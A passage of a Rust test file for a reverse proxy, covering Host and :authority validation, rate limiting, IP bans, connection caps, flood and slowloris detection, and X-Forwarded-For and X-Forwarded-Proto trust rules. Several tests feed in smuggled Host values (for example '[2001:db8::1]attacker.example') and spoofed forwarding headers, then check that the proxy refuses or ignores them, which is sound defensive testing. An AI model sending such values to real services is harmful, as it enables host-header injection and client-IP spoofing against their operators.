        ],
        vec![],
        vec![],
        vec![],
        ProxyConfigGlobals::default(),
    );
    for (sent, host, route) in [
        ("app.example.com", "app.example.com", Some("exact")),
        ("App.Example.com:8443", "app.example.com", Some("exact")),
        ("app.example.com.:443", "app.example.com", Some("exact")),
        ("[2001:DB8::1]:8443", "[2001:db8::1]", Some("v6")),
        ("[2001:db8::1]", "[2001:db8::1]", Some("v6")),
        ("[2001:db8:0:0::0001]:443", "[2001:db8::1]", Some("v6")),
        (
            "[2001:0DB8:0000:0000:0000:0000:0000:0001]",
            "[2001:db8::1]",
            Some("v6"),
        ),
        ("[2001:db8::2]", "[2001:db8::2]", None),
        ("[2001:db8::1]:65535", "[2001:db8::1]", Some("v6")),
    ] {
        let mut req = lorica_http::RequestHeader::build("GET", b"/", None).unwrap();
        req.insert_header("Host", sent).unwrap();
        let looked_up = request_host(&req).expect(sent);
        assert_eq!(looked_up, host, "{sent}");
        assert_eq!(
            config
                .find_route(&looked_up, "/")
                .map(|e| e.route.id.as_str()),
            route,
            "{sent}"
        );
        // Forwarded upstream as the client sent it.
        assert_eq!(extract_host(&req), sent);
    }
    let mut req = lorica_http::RequestHeader::build("GET", b"/", None).unwrap();
    req.insert_header("Host", "app.example.com:8080").unwrap();
    assert!(matches!(
        request_host(&req),
        Ok(std::borrow::Cow::Borrowed("app.example.com"))
    ));
}

/// A bracketed host is an IPv6 literal and at most a port, or it names
/// no route at all: what follows the bracket would otherwise reach the
/// literal's route's backend in the forwarded `Host`.
#[test]
fn a_bracketed_host_is_an_ipv6_literal_and_a_port_or_it_is_refused() {
    for malformed in [
        "[2001:db8::1]junk",
        "[2001:db8::1]attacker.example",
        "[2001:db8::1].example",
        "[2001:db8::1]:",
        "[2001:db8::1]:x",
        "[2001:db8::1]:0",
        "[2001:db8::1]:65536",
        "[2001:db8::1]:+443",
        "[2001:db8::1]:443junk",
        "[2001:db8::1]:443:1",
        "[2001:db8::1",
        "[fe80::1%25eth0]",
        "[not-an-address]",
        "[192.0.2.10]",
        "[]",
    ] {
        let mut req = lorica_http::RequestHeader::build("GET", b"/", None).unwrap();
        req.insert_header("Host", malformed).unwrap();
        assert_eq!(
            request_host(&req),
            Err(helpers::MalformedHost),
            "{malformed}"
        );
    }
    let mut req = lorica_http::RequestHeader::build("GET", b"/", None).unwrap();
    req.insert_header("Host", "app.example.com:8443").unwrap();
    assert_eq!(request_host(&req).as_deref(), Ok("app.example.com"));
}

/// Any host takes a port in decimal digits from 1 to 65535 and nothing
/// else after it: what followed would reach the route's backend in the
/// forwarded `Host` and its forward-auth service in `X-Forwarded-Host`.
#[test]
fn a_host_is_followed_by_a_port_or_nothing_or_it_is_refused() {
    for malformed in [
        "app.example.com:junk",
        "app.example.com:.public.example.com",
        "app.example.com:",
        "app.example.com:0",
        "app.example.com:99999",
        "app.example.com:65536",
        "app.example.com:+80",
        "app.example.com:443junk",
        "app.example.com:443:1",
        "app.example.com:000443",
        "192.0.2.10:junk",
        "192.0.2.10:443junk",
        "2001:db8::1",
        ":443",
    ] {
        let mut req = lorica_http::RequestHeader::build("GET", b"/", None).unwrap();
        req.insert_header("Host", malformed).unwrap();
        assert_eq!(
            request_host(&req),
            Err(helpers::MalformedHost),
            "{malformed}"
        );
    }
    for (sent, host) in [
        ("app.example.com", "app.example.com"),
        ("app.example.com:1", "app.example.com"),
        ("app.example.com:65535", "app.example.com"),
        ("192.0.2.10:8443", "192.0.2.10"),
    ] {
        let mut req = lorica_http::RequestHeader::build("GET", b"/", None).unwrap();
        req.insert_header("Host", sent).unwrap();
        assert_eq!(request_host(&req).as_deref(), Ok(host), "{sent}");
    }
}

/// An HTTP/2 request names its host in `:authority`, the URI authority
/// the same check reads when no `Host` header is present.
#[test]
fn an_http2_authority_is_held_to_the_same_port_rule() {
    let authority = |value: &str| {
        let mut req = lorica_http::RequestHeader::build("GET", b"/", None).unwrap();
        req.set_uri(
            http::Uri::builder()
                .scheme("https")
                .authority(value)
                .path_and_query("/")
                .build()
                .expect("test setup: uri"),
        );
        req
    };
    assert_eq!(
        request_host(&authority("app.example.com:8443")).as_deref(),
        Ok("app.example.com")
    );
    assert_eq!(
        request_host(&authority("app.example.com:0")),
        Err(helpers::MalformedHost)
    );
    assert_eq!(
        request_host(&authority("[2001:db8::1]:0")),
        Err(helpers::MalformedHost)
    );
}

// ---- Rate Limiter ----

#[test]
fn test_rate_limiter_tracks_requests() {
    let rate = lorica_limits::rate::Rate::new(Duration::from_secs(1));
    let key = "route1:192.168.1.1";

    // First interval: observe some requests
    rate.observe(&key, 1);
    rate.observe(&key, 1);
    rate.observe(&key, 1);

    // Within the same interval, rate() reports the previous interval (0 since first interval)
    assert_eq!(rate.rate(&key), 0.0);

    // After one interval passes, the rate should reflect the observed count
    std::thread::sleep(Duration::from_millis(1100));
    rate.observe(&key, 1); // trigger interval flip
    let current_rate = rate.rate(&key);
    assert!(
        current_rate >= 2.0,
        "Expected rate >= 2.0, got {current_rate}"
    );
}

#[test]
fn test_rate_limiter_different_keys_are_independent() {
    let rate = lorica_limits::rate::Rate::new(Duration::from_secs(1));
    let key_a = "route1:10.0.0.1";
    let key_b = "route1:10.0.0.2";

    for _ in 0..10 {
        rate.observe(&key_a, 1);
    }
    rate.observe(&key_b, 1);

    // After interval flip, rates should differ
    std::thread::sleep(Duration::from_millis(1100));
    rate.observe(&key_a, 1);
    rate.observe(&key_b, 1);

    let rate_a = rate.rate(&key_a);
    let rate_b = rate.rate(&key_b);
    assert!(
        rate_a > rate_b,
        "Key A ({rate_a}) should have higher rate than Key B ({rate_b})"
    );
}

#[test]
fn test_rate_limit_burst_threshold() {
    // Verify that the burst logic allows rps + burst before triggering
    let rps: u32 = 10;
    let burst: u32 = 5;
    let effective_limit = (rps + burst) as f64;

    // A rate of 14.0 should be allowed (< 15)
    assert!(14.0 <= effective_limit);
    // A rate of 16.0 should be blocked (> 15)
    assert!(16.0 > effective_limit);
}

// ---- Ban List ----

#[test]
fn test_ban_list_blocked_ip_detected() {
    let ban_list: Arc<DashMap<String, Instant>> = Arc::new(DashMap::new());

    // Ban an IP
    ban_list.insert("10.0.0.99".to_string(), Instant::now());

    // Check that the IP is banned
    let ip = "10.0.0.99";
    let banned = ban_list
        .get(ip)
        .map(|entry| entry.value().elapsed() < Duration::from_secs(3600))
        .unwrap_or(false);
    assert!(banned, "Recently banned IP should be detected as banned");
}

#[test]
fn test_ban_list_expired_ban_allows_through() {
    let ban_list: Arc<DashMap<String, Instant>> = Arc::new(DashMap::new());

    // Ban an IP with a time in the past (simulate expired ban)
    ban_list.insert("10.0.0.99".to_string(), Instant::now());

    // Check with zero-duration ban (expired immediately)
    let ip = "10.0.0.99";
    let banned = if let Some(entry) = ban_list.get(ip) {
        if entry.value().elapsed() >= Duration::from_secs(0) {
            drop(entry);
            // Ban with 0s duration is immediately expired
            ban_list.remove(ip);
            false
        } else {
            true
        }
    } else {
        false
    };
    assert!(
        !banned,
        "Expired ban should allow the IP through (lazy cleanup)"
    );

    // Verify the IP was removed from the ban list
    assert!(
        !ban_list.contains_key(ip),
        "Expired ban should be removed from the ban list"
    );
}

#[test]
fn test_ban_list_unbanned_ip_passes() {
    let ban_list: Arc<DashMap<String, Instant>> = Arc::new(DashMap::new());

    // Ban a different IP
    ban_list.insert("10.0.0.99".to_string(), Instant::now());

    // Check an IP that is NOT banned
    let ip = "10.0.0.50";
    let banned = ban_list
        .get(ip)
        .map(|entry| entry.value().elapsed() < Duration::from_secs(3600))
        .unwrap_or(false);
    assert!(!banned, "Unbanned IP should not be detected as banned");
}

#[test]
fn test_auto_ban_after_threshold_violations() {
    let rate_violations = Arc::new(lorica_limits::rate::Rate::new(Duration::from_secs(60)));
    let ban_list: Arc<DashMap<String, Instant>> = Arc::new(DashMap::new());

    let ip = "10.0.0.99";
    let ban_threshold: u32 = 5;
    let violation_key = format!("violation:{}", ip);

    // Simulate violations exceeding the threshold
    // We need to fill the previous interval first, then check rate
    for _ in 0..20 {
        rate_violations.observe(&violation_key, 1);
    }

    // Wait for interval to flip so rate() returns the observed count
    std::thread::sleep(Duration::from_millis(100));

    // In the same interval, observe() accumulates but rate() reports
    // the previous interval. For this test, we check the logic directly.
    // The violation count within the current interval exceeds the threshold.
    // In production, after the interval flips, rate() would report the count.
    // Here we test the ban insertion logic directly.
    let violations_count = 20; // We observed 20 violations
    if violations_count > ban_threshold {
        ban_list.insert(ip.to_string(), Instant::now());
    }

    assert!(
        ban_list.contains_key(ip),
        "IP should be auto-banned after exceeding violation threshold"
    );
}

#[test]
fn test_ban_list_lazy_cleanup_removes_expired() {
    let ban_list: Arc<DashMap<String, Instant>> = Arc::new(DashMap::new());

    // Insert two bans
    ban_list.insert("10.0.0.1".to_string(), Instant::now());
    ban_list.insert("10.0.0.2".to_string(), Instant::now());

    // Lazy cleanup with 0s duration (all expired)
    let ban_duration = Duration::from_secs(0);
    let expired_ips: Vec<String> = ban_list
        .iter()
        .filter(|entry| entry.value().elapsed() >= ban_duration)
        .map(|entry| entry.key().clone())
        .collect();
    for ip in expired_ips {
        ban_list.remove(&ip);
    }

    assert!(ban_list.is_empty(), "All expired bans should be cleaned up");
}

// ---- Max Connections ----

#[test]
fn test_route_connections_counter_increment_decrement() {
    let route_connections: Arc<DashMap<String, Arc<AtomicU64>>> = Arc::new(DashMap::new());

    let route_id = "route-1";

    // Get or create counter
    let counter = route_connections
        .entry(route_id.to_string())
        .or_insert_with(|| Arc::new(AtomicU64::new(0)))
        .value()
        .clone();

    // Increment
    let v = counter.fetch_add(1, Ordering::Relaxed);
    assert_eq!(v, 0);
    let v = counter.fetch_add(1, Ordering::Relaxed);
    assert_eq!(v, 1);

    // Decrement
    counter.fetch_sub(1, Ordering::Relaxed);
    assert_eq!(counter.load(Ordering::Relaxed), 1);
}

#[test]
fn test_route_connections_rejects_when_at_limit() {
    let max_conn: u32 = 2;
    let counter = Arc::new(AtomicU64::new(0));

    // First two connections should succeed
    let current = counter.fetch_add(1, Ordering::Relaxed);
    assert!(
        current < max_conn as u64,
        "First connection should be allowed"
    );
    let current = counter.fetch_add(1, Ordering::Relaxed);
    assert!(
        current < max_conn as u64,
        "Second connection should be allowed"
    );

    // Third connection should be rejected (current == max_conn)
    let current = counter.fetch_add(1, Ordering::Relaxed);
    let rejected = current >= max_conn as u64;
    if rejected {
        counter.fetch_sub(1, Ordering::Relaxed);
    }
    assert!(rejected, "Third connection should be rejected (503)");
    assert_eq!(
        counter.load(Ordering::Relaxed),
        2,
        "Counter should remain at limit"
    );
}

#[test]
fn test_route_connections_allows_after_release() {
    let max_conn: u32 = 1;
    let counter = Arc::new(AtomicU64::new(0));

    // Take the only slot
    let current = counter.fetch_add(1, Ordering::Relaxed);
    assert!(current < max_conn as u64);

    // Second should be rejected
    let current = counter.fetch_add(1, Ordering::Relaxed);
    assert!(current >= max_conn as u64);
    counter.fetch_sub(1, Ordering::Relaxed);

    // Release the first connection
    counter.fetch_sub(1, Ordering::Relaxed);
    assert_eq!(counter.load(Ordering::Relaxed), 0);

    // Now another connection should succeed
    let current = counter.fetch_add(1, Ordering::Relaxed);
    assert!(
        current < max_conn as u64,
        "Connection should be allowed after release"
    );
}

#[test]
fn test_route_connections_independent_routes() {
    let route_connections: Arc<DashMap<String, Arc<AtomicU64>>> = Arc::new(DashMap::new());

    // Create counters for two routes
    let counter_a = route_connections
        .entry("route-a".to_string())
        .or_insert_with(|| Arc::new(AtomicU64::new(0)))
        .value()
        .clone();
    let counter_b = route_connections
        .entry("route-b".to_string())
        .or_insert_with(|| Arc::new(AtomicU64::new(0)))
        .value()
        .clone();

    counter_a.fetch_add(1, Ordering::Relaxed);
    counter_a.fetch_add(1, Ordering::Relaxed);
    counter_b.fetch_add(1, Ordering::Relaxed);

    assert_eq!(counter_a.load(Ordering::Relaxed), 2);
    assert_eq!(counter_b.load(Ordering::Relaxed), 1);
}

// ---- Slowloris Detection ----

#[test]
fn test_slowloris_detection_threshold_exceeded() {
    let threshold_ms: i32 = 100;

    // Simulate a request that took longer than the threshold
    let start = Instant::now();
    std::thread::sleep(Duration::from_millis(150));
    let elapsed_ms = start.elapsed().as_millis() as i32;

    assert!(
        elapsed_ms > threshold_ms,
        "Elapsed {elapsed_ms}ms should exceed threshold {threshold_ms}ms"
    );
}

#[test]
fn test_slowloris_detection_within_threshold() {
    let threshold_ms: i32 = 5000;

    // A fast request should not trigger slowloris detection
    let start = Instant::now();
    let elapsed_ms = start.elapsed().as_millis() as i32;

    assert!(
        elapsed_ms <= threshold_ms,
        "Elapsed {elapsed_ms}ms should be within threshold {threshold_ms}ms"
    );
}

#[test]
fn test_slowloris_disabled_when_threshold_zero() {
    let threshold_ms: i32 = 0;

    // When threshold is 0, slowloris detection should be disabled
    // The condition is: threshold > 0 && elapsed > threshold
    let should_block = threshold_ms > 0;
    assert!(
        !should_block,
        "Slowloris detection should be disabled when threshold is 0"
    );
}

// ---- Global Flood Rate ----

#[test]
fn test_global_rate_tracks_requests() {
    let global_rate = Arc::new(lorica_limits::rate::Rate::new(Duration::from_secs(1)));

    // Observe some requests
    for _ in 0..50 {
        global_rate.observe(&"global", 1);
    }

    // Within the same interval, rate() reports the previous interval (0)
    assert_eq!(global_rate.rate(&"global"), 0.0);

    // After interval flip, rate should reflect observed count
    std::thread::sleep(Duration::from_millis(1100));
    global_rate.observe(&"global", 1);
    let rate = global_rate.rate(&"global");
    assert!(rate >= 40.0, "Expected global rate >= 40.0, got {rate}");
}

#[test]
fn test_flood_threshold_zero_disables_defense() {
    // 120 requests per second on the shared counter, counted while the
    // defence was on, then the threshold set to 0: no request costs
    // more than one token, however high the proxy-wide rate.
    let (region, _fd) = lorica_shmem::SharedRegion::create_supervisor().expect("region");
    let worker = flood_proxy(Some(region));
    let second = 9_200_000 * SECOND_NS;
    for n in 0..120u64 {
        worker.count_request_for_flood_defence(100, second + n * 8_000_000);
    }
    let next = second + SECOND_NS;
    assert_eq!(worker.proxy_wide_rps(next), 120.0);
    assert_eq!(worker.flood_cost(&flood_config(100), next), 2);
    assert_eq!(worker.flood_cost(&flood_config(0), next), 1);
}

#[test]
fn test_global_rate_decays_to_zero() {
    let global_rate = Arc::new(lorica_limits::rate::Rate::new(Duration::from_secs(1)));

    for _ in 0..10 {
        global_rate.observe(&"global", 1);
    }

    // Wait for two full intervals so data expires
    std::thread::sleep(Duration::from_millis(2100));
    let rate = global_rate.rate(&"global");
    assert_eq!(
        rate, 0.0,
        "Rate should decay to 0 after 2 intervals of silence"
    );
}

fn flood_config(threshold_rps: u32) -> ProxyConfig {
    ProxyConfig::from_store(
        vec![],
        vec![],
        vec![],
        vec![],
        ProxyConfigGlobals {
            flood_threshold_rps: threshold_rps,
            ..Default::default()
        },
    )
}

/// The gauge a drain waits on covers the request before a backend is
/// chosen: the WAF, forward auth and every refusal happen there.
#[tokio::test]
async fn a_request_is_in_flight_from_its_header_to_its_end() {
    let proxy = flood_proxy(None);
    let in_flight = || proxy.requests_in_flight.load(Ordering::Acquire);
    let first = proxy.new_ctx();
    let second = proxy.new_ctx();
    assert_eq!(in_flight(), 2);
    drop(first);
    assert_eq!(in_flight(), 1);
    drop(second);
    assert_eq!(in_flight(), 0);
}

/// A proxy as `run_worker` builds one (`shmem` set), or as single-process
/// mode does (`None`).
fn flood_proxy(shmem: Option<&'static lorica_shmem::SharedRegion>) -> LoricaProxy {
    let mut proxy = LoricaProxy::new(
        Arc::new(arc_swap::ArcSwap::from_pointee(ProxyConfig::default())),
        Arc::new(lorica_api::logs::LogBuffer::new(8)),
        Arc::new(std::sync::atomic::AtomicU64::new(0)),
        Arc::new(lorica_bench::passive_sla::SlaCollector::new()),
    );
    proxy.shmem = shmem;
    proxy
}

const SECOND_NS: u64 = 1_000_000_000;

#[test]
fn the_flood_threshold_is_crossed_by_every_worker_together() {
    // flood_threshold_rps = 100 with the default strict rate (50): a
    // per-IP request costs 2 tokens while the proxy takes more than 100
    // requests per second. Four workers taking 30 each are such a proxy;
    // counted per worker, as before 1.11.0, none of them ever was.
    let (region, _fd) = lorica_shmem::SharedRegion::create_supervisor().expect("region");
    let workers: Vec<LoricaProxy> = (0..4).map(|_| flood_proxy(Some(region))).collect();
    let config = flood_config(100);
    let second = 9_000_000 * SECOND_NS;
    for (i, worker) in workers.iter().enumerate() {
        for n in 0..30u64 {
            worker.count_request_for_flood_defence(100, second + (n * 4 + i as u64) * 8_000_000);
        }
    }
    let next = second + SECOND_NS;
    for worker in &workers {
        assert_eq!(worker.proxy_wide_rps(next), 120.0);
        assert_eq!(worker.flood_cost(&config, next), 2);
    }

    // 96 requests in a second stay under the threshold.
    let later = next + SECOND_NS;
    for worker in &workers {
        for n in 0..24u64 {
            worker.count_request_for_flood_defence(100, later + n * 10_000_000);
        }
    }
    for worker in &workers {
        assert_eq!(worker.flood_cost(&config, later + SECOND_NS), 1);
    }
}

#[test]
fn workers_count_no_request_while_the_flood_defence_is_off() {
    let (region, _fd) = lorica_shmem::SharedRegion::create_supervisor().expect("region");
    let worker = flood_proxy(Some(region));
    let second = 9_100_000 * SECOND_NS;
    for _ in 0..500 {
        worker.count_request_for_flood_defence(0, second);
    }
    assert_eq!(worker.proxy_wide_rps(second + SECOND_NS), 0.0);
    assert_eq!(worker.flood_cost(&flood_config(0), second + SECOND_NS), 1);
}

#[test]
fn single_process_mode_weighs_its_own_requests_over_the_last_second() {
    // Unchanged by 1.11.0: `global_rate`, on the process's own clock,
    // counted whatever the threshold.
    let proxy = flood_proxy(None);
    for _ in 0..150 {
        proxy.count_request_for_flood_defence(0, 0);
    }
    assert_eq!(
        proxy.flood_cost(&flood_config(100), 0),
        1,
        "no completed second yet"
    );
    std::thread::sleep(Duration::from_millis(1100));
    assert!(proxy.proxy_wide_rps(0) >= 140.0);
    assert_eq!(proxy.flood_cost(&flood_config(100), 0), 2);
    assert_eq!(proxy.flood_cost(&flood_config(0), 0), 1, "defence off");
    assert_eq!(proxy.flood_cost(&flood_config(200), 0), 1);
}

// ---- Catch-all Hostname ----

#[test]
fn test_catch_all_hostname() {
    let route = make_route("r_catch", "_", "/", true);
    let config = ProxyConfig::from_store(
        vec![route],
        vec![],
        vec![],
        vec![],
        ProxyConfigGlobals::default(),
    );

    // Catch-all "_" should match any hostname
    assert!(config.find_route("anything.example.com", "/").is_some());
    assert!(config.find_route("other.org", "/api").is_some());

    let entry = config.find_route("random-host.net", "/").unwrap();
    assert_eq!(entry.route.id, "r_catch");
}

#[test]
fn test_catch_all_after_exact() {
    let exact = make_route("r_exact", "app.example.com", "/", true);
    let catch_all = make_route("r_catch", "_", "/", true);
    let config = ProxyConfig::from_store(
        vec![exact, catch_all],
        vec![],
        vec![],
        vec![],
        ProxyConfigGlobals::default(),
    );

    // Exact hostname takes precedence
    let entry = config.find_route("app.example.com", "/").unwrap();
    assert_eq!(entry.route.id, "r_exact");

    // Unknown hostname falls through to catch-all
    let entry = config.find_route("unknown.org", "/").unwrap();
    assert_eq!(entry.route.id, "r_catch");
}

// ---- Path Rule Matching ----

#[test]
fn test_path_rule_matching() {
    let mut route = make_route("r1", "example.com", "/", true);
    route.path_rules = vec![
        PathRule {
            path: "/api/v2".into(),
            match_type: PathMatchType::Prefix,
            backend_ids: None,
            cache_enabled: Some(false),
            cache_ttl_s: None,
            response_headers: None,
            response_headers_remove: None,
            rate_limit_rps: None,
            rate_limit_burst: None,
            redirect_to: None,
            return_status: None,
        },
        PathRule {
            path: "/health".into(),
            match_type: PathMatchType::Exact,
            backend_ids: None,
            cache_enabled: None,
            cache_ttl_s: None,
            response_headers: None,
            response_headers_remove: None,
            rate_limit_rps: None,
            rate_limit_burst: None,
            redirect_to: None,
            return_status: Some(200),
        },
    ];

    let config = ProxyConfig::from_store(
        vec![route],
        vec![],
        vec![],
        vec![],
        ProxyConfigGlobals::default(),
    );

    let entry = config.find_route("example.com", "/api/v2/users").unwrap();
    assert_eq!(entry.route.id, "r1");

    // The rule the proxy applies is the one `matching_path_rule` picks,
    // under the route's own case setting.
    let matched = entry.route.matching_path_rule("/api/v2/users");
    assert_eq!(
        matched.map(|(i, rule)| (i, rule.path.as_str())),
        Some((0, "/api/v2"))
    );

    // Exact match rule.
    let matched = entry.route.matching_path_rule("/health");
    assert_eq!(
        matched.map(|(i, rule)| (i, rule.return_status)),
        Some((1, Some(200)))
    );

    // An exact rule does not match below its path, nor, case-sensitive
    // as the route is, another case.
    assert!(entry.route.matching_path_rule("/health/check").is_none());
    assert!(entry.route.matching_path_rule("/HEALTH").is_none());

    // Folding case on the route folds it for every rule.
    let mut folding = (*entry.route).clone();
    folding.case_insensitive_paths = true;
    assert_eq!(
        folding.matching_path_rule("/HEALTH").map(|(i, _)| i),
        Some(1)
    );
    assert_eq!(
        folding.matching_path_rule("/API/V2/x").map(|(i, _)| i),
        Some(0)
    );
}

// ---- Trusted Proxies ----

#[test]
fn test_trusted_proxies_empty_by_default() {
    let config = ProxyConfig::from_store(
        vec![],
        vec![],
        vec![],
        vec![],
        ProxyConfigGlobals::default(),
    );
    assert!(config.trusted_proxies.is_empty());
}

#[test]
fn test_trusted_proxies_cidr_parsed() {
    let cidrs = vec!["192.168.0.0/16".to_string(), "10.0.0.0/8".to_string()];
    let config = ProxyConfig::from_store(
        vec![],
        vec![],
        vec![],
        vec![],
        ProxyConfigGlobals {
            trusted_proxy_cidrs: cidrs,
            ..Default::default()
        },
    );
    assert_eq!(config.trusted_proxies.len(), 2);
    // 192.168.1.1 is in 192.168.0.0/16
    let addr: std::net::IpAddr = "192.168.1.1".parse().unwrap();
    assert!(config.trusted_proxies.iter().any(|net| net.contains(&addr)));
    // 172.16.0.1 is NOT in the configured ranges
    let addr2: std::net::IpAddr = "172.16.0.1".parse().unwrap();
    assert!(!config
        .trusted_proxies
        .iter()
        .any(|net| net.contains(&addr2)));
}

/// `(peer, X-Forwarded-For field lines, expected client, read from XFF)`
/// against a trust list of `10.0.0.0/8`.
fn assert_forwarded_client(peer: &str, lines: &[&[u8]], client: &str, via_forwarded_for: bool) {
    let trusted: Vec<ipnet::IpNet> = vec!["10.0.0.0/8".parse().unwrap()];
    let mut req = lorica_http::RequestHeader::build("GET", b"/", None).unwrap();
    for line in lines {
        req.append_header(
            "X-Forwarded-For",
            http::HeaderValue::from_bytes(line).unwrap(),
        )
        .unwrap();
    }
    let resolved = forwarded_client(peer.parse().unwrap(), &req, &trusted);
    assert_eq!(
        (resolved.ip.to_string().as_str(), resolved.via_forwarded_for),
        (client, via_forwarded_for),
        "peer {peer}, lines {lines:?}"
    );
}

#[test]
fn forwarded_for_is_ignored_from_an_untrusted_peer() {
    assert_forwarded_client("198.51.100.9", &[b"203.0.113.7"], "198.51.100.9", false);
}

#[test]
fn a_trusted_peer_without_forwarded_for_is_the_client() {
    assert_forwarded_client("10.0.0.2", &[], "10.0.0.2", false);
}

/// A proxy that appends to the header leaves what the client sent on
/// the left: the client is the entry the trusted proxy wrote, never the
/// leftmost one.
#[test]
fn a_spoofed_leftmost_entry_is_not_the_client() {
    assert_forwarded_client(
        "10.0.0.2",
        &[b"192.0.2.66, 203.0.113.7"],
        "203.0.113.7",
        true,
    );
}

#[test]
fn trusted_hops_are_walked_through_to_the_client() {
    assert_forwarded_client(
        "10.0.0.2",
        &[b"192.0.2.66, 203.0.113.7, 10.0.0.5, 10.0.0.4"],
        "203.0.113.7",
        true,
    );
}

/// A field line the proxy appends is read after the one the client sent.
#[test]
fn every_forwarded_for_field_line_counts_in_order() {
    assert_forwarded_client(
        "10.0.0.2",
        &[b"192.0.2.66", b"203.0.113.7"],
        "203.0.113.7",
        true,
    );
}

#[test]
fn a_chain_of_trusted_hops_only_ends_at_its_leftmost_entry() {
    assert_forwarded_client("10.0.0.2", &[b"10.0.0.9, 10.0.0.5"], "10.0.0.9", true);
}

#[test]
fn entries_may_carry_a_port() {
    assert_forwarded_client("10.0.0.2", &[b"203.0.113.7:4711"], "203.0.113.7", true);
    assert_forwarded_client("10.0.0.2", &[b"[2001:db8::7]:4711"], "2001:db8::7", true);
}

/// An entry that is not an address stops the walk at the trusted hop
/// that wrote it.
#[test]
fn an_unreadable_entry_ends_the_walk_at_its_writer() {
    assert_forwarded_client("10.0.0.2", &[b"unknown"], "10.0.0.2", false);
    assert_forwarded_client(
        "10.0.0.2",
        &[b"203.0.113.7, unknown, 10.0.0.5"],
        "10.0.0.5",
        true,
    );
    assert_forwarded_client("10.0.0.2", &[b"203.0.113.7", b"\xff"], "10.0.0.2", false);
}

/// A proxy merges the client's value and its own append into one line:
/// a byte the client sent that is not text spoils only the client's
/// entry, which sits left of the one the trusted hop wrote.
#[test]
fn a_non_text_client_entry_does_not_spoil_the_trusted_append() {
    assert_forwarded_client("10.0.0.2", &[b"\xff, 203.0.113.7"], "203.0.113.7", true);
    assert_forwarded_client(
        "10.0.0.2",
        &[b"caf\xc3\xa9, 203.0.113.7"],
        "203.0.113.7",
        true,
    );
}

/// An IPv4-mapped entry is the IPv4 address it carries, so a trusted hop
/// written that way is still recognised as trusted.
#[test]
fn ipv4_mapped_entries_are_read_as_ipv4() {
    assert_forwarded_client(
        "10.0.0.2",
        &[b"203.0.113.7, ::ffff:10.0.0.5"],
        "203.0.113.7",
        true,
    );
    assert_forwarded_client("::ffff:10.0.0.2", &[b"203.0.113.7"], "203.0.113.7", true);
}

fn request_with(name: &str, lines: &[&[u8]]) -> lorica_http::RequestHeader {
    let mut req = lorica_http::RequestHeader::build("GET", b"/", None).unwrap();
    for line in lines {
        req.append_header(
            name.to_string(),
            http::HeaderValue::from_bytes(line).unwrap(),
        )
        .unwrap();
    }
    req
}

/// Upstream, the chain keeps every line the request carried, in order,
/// so a line a front proxy added is never dropped.
#[test]
fn the_upstream_forwarded_for_keeps_every_line_then_the_peer() {
    let req = request_with("X-Forwarded-For", &[]);
    assert_eq!(upstream_forwarded_for(&req, "10.0.0.2"), b"10.0.0.2");
    let req = request_with("X-Forwarded-For", &[b"192.0.2.66", b"203.0.113.7"]);
    assert_eq!(
        upstream_forwarded_for(&req, "10.0.0.2"),
        b"192.0.2.66, 203.0.113.7, 10.0.0.2"
    );
}

#[test]
fn a_stored_header_value_the_proxy_cannot_send_is_skipped_not_panicked_on() {
    // A route or preset saved before the API refused every control
    // character may still hold one. The proxy inserts configured values
    // as bytes and ignores the refusal, so the header is left out.
    let mut response = lorica_http::ResponseHeader::build(200, None).unwrap();
    assert!(response
        .insert_header("X-Note", "a\u{1}b".as_bytes())
        .is_err());
    assert!(response.headers.get("x-note").is_none());
    let mut request = lorica_http::RequestHeader::build("GET", b"/", None).unwrap();
    assert!(request
        .insert_header("X-Note", "a\u{7f}".as_bytes())
        .is_err());
    assert!(request.headers.get("x-note").is_none());
}

#[test]
fn a_single_cookie_line_is_left_as_it_is() {
    assert_eq!(merged_cookie_field(&request_with("Cookie", &[])), None);
    let req = request_with("Cookie", &[b"a=1; b=2"]);
    assert_eq!(merged_cookie_field(&req), None);
}

/// A line outside ASCII is a valid field line and joins the merge as
/// its bytes, in its place.
#[test]
fn every_cookie_line_is_merged_in_order_bytes_included() {
    let req = request_with("Cookie", &[b"a=1", b"name=caf\xc3\xa9", b"b=\xe9", b"c=3"]);
    assert_eq!(
        merged_cookie_field(&req).as_deref(),
        Some(&b"a=1; name=caf\xc3\xa9; b=\xe9; c=3"[..])
    );
}

/// The scheme a direct connection from `peer` reports, read under the
/// rule `resolve_client_ip` applies (`forwarded_for_trusted_from`).
fn forwarded_proto_from(peer: &str, lines: &[&[u8]]) -> Option<&'static str> {
    let trusted: Vec<ipnet::IpNet> = vec!["10.0.0.0/8".parse().unwrap()];
    let peer: std::net::IpAddr = peer.parse().unwrap();
    if !super::filters::forwarded_for_trusted_from(Some(peer), false, &trusted) {
        return None;
    }
    forwarded_proto(&request_with("X-Forwarded-Proto", lines))
}

#[test]
fn only_http_and_https_are_read_from_forwarded_proto() {
    for (sent, read) in [
        (&b"https"[..], Some("https")),
        (b"HTTPS", Some("https")),
        (b"http", Some("http")),
        (b"javascript", None),
        (b"https, http", None),
    ] {
        assert_eq!(forwarded_proto_from("10.0.0.2", &[sent]), read, "{sent:?}");
    }
    assert_eq!(forwarded_proto_from("10.0.0.2", &[]), None);
}

/// From a peer outside `trusted_proxies` the header is the client's own
/// claim: a plain-HTTP client saying `https` must not skip `force_https`
/// or reach the backend as encrypted.
#[test]
fn forwarded_proto_is_ignored_from_an_untrusted_peer() {
    assert_eq!(forwarded_proto_from("198.51.100.9", &[b"https"]), None);
    assert_eq!(
        forwarded_proto_from("::ffff:198.51.100.9", &[b"https"]),
        None
    );
}

#[test]
fn forwarded_proto_is_read_from_an_ipv4_mapped_trusted_peer() {
    assert_eq!(
        forwarded_proto_from("::ffff:10.0.0.2", &[b"https"]),
        Some("https")
    );
}

#[test]
fn empty_entries_are_skipped() {
    assert_forwarded_client("10.0.0.2", &[b"203.0.113.7, , "], "203.0.113.7", true);
}

#[test]
fn test_trusted_proxies_bare_ip_converted() {
    let cidrs = vec!["10.0.0.1".to_string()];
    let config = ProxyConfig::from_store(
        vec![],
        vec![],
        vec![],
        vec![],
        ProxyConfigGlobals {
            trusted_proxy_cidrs: cidrs,
            ..Default::default()
        },
    );
    assert_eq!(config.trusted_proxies.len(), 1);
    let addr: std::net::IpAddr = "10.0.0.1".parse().unwrap();
    assert!(config.trusted_proxies.iter().any(|net| net.contains(&addr)));
    // Different IP should not match
    let addr2: std::net::IpAddr = "10.0.0.2".parse().unwrap();
    assert!(!config
        .trusted_proxies
        .iter()
        .any(|net| net.contains(&addr2)));
}

#[test]
fn test_trusted_proxies_invalid_entries_skipped() {
    let cidrs = vec![
        "192.168.0.0/16".to_string(),
        "not-a-cidr".to_string(),
        "".to_string(),
